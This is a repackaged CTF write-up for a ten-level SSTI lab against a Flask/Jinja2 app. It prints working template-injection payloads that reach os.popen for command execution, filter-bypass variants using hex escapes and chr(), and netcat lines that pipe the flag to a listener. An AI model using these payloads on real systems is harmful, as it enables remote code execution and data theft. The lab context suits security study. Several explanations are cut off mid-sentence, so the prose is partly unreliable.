# SSTI Labs (by X3NNY) writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E461EB618BB3A2A2`
> Repository: Adamkadaban/CTFs
> Original path: 2.Labs/SSTI_Labs/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/2.Labs/SSTI_Labs/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTFs
**Difficulty:** 

## Description

When we input {{7*'7'}}, Twig would output 49, while Jinja2/Flask output 7777777

## Concept

When we input {{7*'7'}}, Twig would output 49, while Jinja2/Flask output 7777777

## Objective

Reproduce the documented solution for SSTI Labs (by X3NNY) writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Level 1
- Level 2
- Level 3
- Level 4

## Tools

netcat, python, strings, file

## Phases

### analysis: Level 1

First, we can test for template injection by typing in {{7 + 7}}, which gives us Hello 14, which proves it is evaluating our input (and thus has SSTI) This is a basic problem. It doesn't seem like theres any input sanitization Here, our goal should be to find a function so we can look for the globals and run a command. Note: All these commands have to be included in the template structure {{}} because of how flask handles templating Interestingly, the python interpreter uses python itself intern

**Expected:** # look at files
{{ " ".__class__.__base__ .__subclasses__()[140].__init__.__globals__['sys'].modules['os'].popen('ls').read() }}

# cat files
{{ " ".__class__.__base__ .__subclasses__()[140].__init__.__globals__['sys'].modules['os'].popen('cat flag').read() }}

### analysis: Level 2

Immediately, it looks like even something as basic as {{7 + 7}} or {{7}} returns Hello WAF Testing more, it looks like {{ in particular is a blocked string We can bypass this, as flask has more than one template type For example, there is a {%%} template that is used for conditional checks Unfortunately, this doesn't display anything, so our RCE is completely blind. To account for this, we're going to cat our output with the command cat flag | nc 127.0.0.1 4444 We can listen for a connection wit

**Expected:** {% if url_for.__globals__.os.popen('cat flag | nc 127.0.0.1 4444').read() == 'blah' %}{% endif %}

### analysis: Level 3

Here, no matter what we input, we only see wrong or correct as an output This is a classic blind SSTI problem Once again, we can use netcat to serve the file to us on our local machine It looks like there isn't any WAF on this level, so we can use roughly the same payload as last time:

**Expected:** {{ url_for.__globals__.os.popen('cat flag | nc 127.0.0.1 4444') }}

### analysis: Level 4

For this level, it looks like {{, }}, {{7 + 7}}, and {{7 * '7'}} all work, but [ and ] are blocked Thus, we can do exactly what we did in level 1:

**Expected:** {{ url_for.__globals__.os.popen('cat flag').read() }}

### analysis: Level 5

For this level, it seems like single and double quotes are blocked At first I wanted to use chr() to convert digits into an ascii representation of the string, but flask doesn't have a built-in chr() function Fortunately, we can still access python's chr() function To figure out the integer representation of 'flag', i used [ord(i) for i in 'flag'], which gave me the numbers [102, 108, 97, 103] Here's the payload I used:

**Expected:** {{ url_for.__globals__.__builtins__.open(url_for.__globals__.__builtins__.chr(102) + url_for.__globals__.__builtins__.chr(108) + url_for.__globals__.__builtins__.chr(97) + url_for.__globals__.__builtins__.chr(103)).read()}}

### analysis: Level 6

It looks like in this level, we can't use any underscores Luckily, flask processes hex characters, so we can replace all our blocked characters with hex bytes In this case, an underscore is 0x5f Here is the original payload along with the underscores converted to hex:

**Expected:** {{ " ".__class__.__base__ .__subclasses__()[140].__init__.__globals__['sys'].modules['os'].popen('cat flag').read() }}

{{""["\x5f\x5fclass\x5f\x5f"]["\x5f\x5fbase\x5f\x5f"]["\x5f\x5fsubclasses\x5f\x5f"]()[140]["\x5f\x5finit\x5f\x5f"]["\x5f\x5fglobals\x5f\x5f"]['sys'].modules.os.popen('cat flag').read() }}

### analysis: Level 7

This level doesn't allow dots We can do somethin similar to what we did in the last one and use give all the properties as strings: Here is the original payload along with the dots removed and all functions placed inside quotes and square brackets

**Expected:** {{ " ".__class__.__base__ .__subclasses__()[140].__init__.__globals__['sys'].modules['os'].popen('cat flag').read() }}

{{ " "["__class__"]["__base__"]["__subclasses__"]()[140]["__init__"]["__globals__"]['sys']["modules"]['os']["popen"]('cat flag')["read"]() }}

### analysis: Level 8

This doesn't allow us to include "class", "base", "globals", or "popen" Thus, we can just convert everything to hex like we did before Here is the original payload along with all the characters converted to hex:

**Expected:** {{ url_for.__globals__.os.popen('cat flag').read() }}

{{ url_for["\x5f\x5f\x67\x6c\x6f\x62\x61\x6c\x73\x5f\x5f"].os["\x70\x6f\x70\x65\x6e"]('cat flag').read() }}

### analysis: Level 9

For this level, the hardest part was finding out what was blocked! Turns out, any digit was blocked Luckily, we can use the same payload we've been using for a while without any numbers

**Expected:** {{ url_for.__globals__.os.popen('cat flag').read() }}

### analysis: Level 10

Once again, I had a lot of trouble finding out what was blacklisted config, which is a global variable passed by default, is set to None on this level Usually, this is a good way to find out more about what's running on the server Luckily we don't really need to use config to get the flag, but I'll show how to do some other things When we type in {{config}} nothing shows up This could be due to WAF, but I decided to look more into it. Turns out, config is set to None here. Here's the payload to

**Expected:** {{ url_for.__globals__.__builtins__.locals()}}
...
{{ url_for.__globals__.__builtins__.open('flag').read()}}

**Fallback:** When we type in {{config}} nothing shows up This could be due to WAF, but I decided to look more into it.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `2.Labs/SSTI_Labs/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/2.Labs/SSTI_Labs/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
